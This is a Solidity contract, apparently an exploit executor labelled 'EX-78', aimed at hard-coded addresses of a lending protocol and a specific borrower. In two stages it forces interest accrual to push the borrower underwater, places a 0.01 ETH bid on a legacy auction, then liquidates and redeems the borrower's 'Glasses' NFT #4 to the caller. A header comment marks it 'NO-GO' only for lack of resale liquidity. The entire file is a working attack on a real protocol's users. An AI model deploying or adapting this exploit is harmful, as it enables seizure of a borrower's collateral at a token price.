// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IMTokenE {
    function accrueInterest(uint240 mToken) external returns (uint);
    function borrowBalanceStored(address account, uint240 mToken) external view returns (uint);
}
interface IMtrollerE {
    function getAccountLiquidity(address account) external view returns (uint, uint, uint);
    function liquidateERC721Allowed(uint240 mToken) external returns (uint);
}
interface IMERC721E {
    function ownerOf(uint256 tokenId) external view returns (address);
    function startGracePeriod(uint240 mToken) external returns (uint);
    function liquidateToPaymentToken(uint240 mToken) external returns (uint);
    function lastBlockGracePeriod(uint240 mToken) external view returns (uint);
    function redeem(uint240 mToken) external returns (uint);
}
interface IOldAuctionE {
    function addOfferETH(uint240 mToken) external payable;
    function getMaxOffer(uint240 mToken) external view returns (uint256);
    function getMaxOfferor(uint240 mToken) external view returns (address);
    function getCurrentOfferCount(uint240 mToken) external view returns (uint256);
}
interface IERC721E {
    function ownerOf(uint256 tokenId) external view returns (address);
    function transferFrom(address from, address to, uint256 tokenId) external;
}

/// @title EX-78 atomic stages for MMO Glasses stale-accrual / zero-min-offer liquidation.
/// VERDICT NO-GO at live state because the acquired Glasses NFT has no observable exit liquidity.
/// Stage1 (atomic): permissionless accrueInterest -> startGracePeriod -> legacy 0.01 ETH addOfferETH.
/// Stage2 (after 10,000 blocks, atomic): liquidateToPaymentToken -> redeem -> transfer NFT #4 to owner.
contract Ex78Executor {
    address constant MTROLLER = 0xB960a46A104bA43d20007a2A63C327F58AFbCa40;
    address constant METHER   = 0xDdf26F3529CA4dC30f484b4F9d3A7ce0b7BD1562;
    address constant MNFT     = 0x628edd22D7064f8983674cc10b667288E4a3C968;
    address constant AUCTION  = 0xEAAd05Ad0D315f4c9D01D523Ded8bc5a84117396;
    address constant GLASSES  = 0xe1A6c315Ea52cC5A80AC312096fEAf490E80a410;
    uint240 constant MTOKEN_NFT = 0x2000000000000000003628EDd22D7064F8983674cc10b667288e4a3c968;
    uint240 constant ETH_ID = 0x1000000000000000001ddf26f3529ca4dc30f484b4f9d3a7ce0b7bd1562;
    address constant BORROWER = 0x8d481496C355f5D4318618A8365aB1D51D440a2C;

    address public immutable owner;

    constructor(address _owner) {
        require(_owner != address(0), "owner");
        owner = _owner;
    }

    receive() external payable {}

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    function stage1() external payable {
        require(msg.sender == owner, "EX78: owner only");
        require(msg.value == 0.01 ether, "EX78: bid must be 0.01 ETH");
        require(IMERC721E(MNFT).ownerOf(uint256(MTOKEN_NFT)) == BORROWER, "EX78: mNFT owner changed");
        require(IMERC721E(MNFT).lastBlockGracePeriod(MTOKEN_NFT) == 0, "EX78: grace already started");
        require(IOldAuctionE(AUCTION).getCurrentOfferCount(MTOKEN_NFT) == 0, "EX78: existing offer");
        uint aerr = IMTokenE(METHER).accrueInterest(ETH_ID);
        require(aerr == 0, "EX78: accrueInterest failed");
        (, , uint shortfall) = IMtrollerE(MTROLLER).getAccountLiquidity(BORROWER);
        require(shortfall > 0, "EX78: not underwater after accrual");
        require(IMtrollerE(MTROLLER).liquidateERC721Allowed(MTOKEN_NFT) == 0, "EX78: liquidation not allowed");
        uint gerr = IMERC721E(MNFT).startGracePeriod(MTOKEN_NFT);
        require(gerr == 0, "EX78: startGracePeriod failed");
        uint graceEnd = IMERC721E(MNFT).lastBlockGracePeriod(MTOKEN_NFT);
        require(graceEnd > block.number, "EX78: bad grace end");
        IOldAuctionE(AUCTION).addOfferETH{value: 0.01 ether}(MTOKEN_NFT);
        require(IOldAuctionE(AUCTION).getMaxOffer(MTOKEN_NFT) == 0.01 ether, "EX78: bid not recorded");
        require(IOldAuctionE(AUCTION).getMaxOfferor(MTOKEN_NFT) == address(this), "EX78: not max offeror");
    }

    function stage2() external {
        require(msg.sender == owner, "EX78: owner only");
        uint graceEnd = IMERC721E(MNFT).lastBlockGracePeriod(MTOKEN_NFT);
        require(graceEnd > 0 && block.number > graceEnd, "EX78: grace not elapsed");
        require(IOldAuctionE(AUCTION).getMaxOfferor(MTOKEN_NFT) == address(this), "EX78: no longer highest bidder");
        require(IOldAuctionE(AUCTION).getMaxOffer(MTOKEN_NFT) == 0.01 ether, "EX78: bid changed");
        require(IMERC721E(MNFT).ownerOf(uint256(MTOKEN_NFT)) == BORROWER, "EX78: mNFT owner changed");
        require(IMtrollerE(MTROLLER).liquidateERC721Allowed(MTOKEN_NFT) == 0, "EX78: liquidation not allowed");
        uint lerr = IMERC721E(MNFT).liquidateToPaymentToken(MTOKEN_NFT);
        require(lerr == 0, "EX78: liquidation failed");
        require(IMERC721E(MNFT).ownerOf(uint256(MTOKEN_NFT)) == address(this), "EX78: mNFT not received");
        uint rerr = IMERC721E(MNFT).redeem(MTOKEN_NFT);
        require(rerr == 0, "EX78: redeem failed");
        require(IERC721E(GLASSES).ownerOf(4) == address(this), "EX78: underlying NFT not received");
        IERC721E(GLASSES).transferFrom(address(this), owner, 4);
        require(IERC721E(GLASSES).ownerOf(4) == owner, "EX78: NFT not transferred to owner");
    }
}
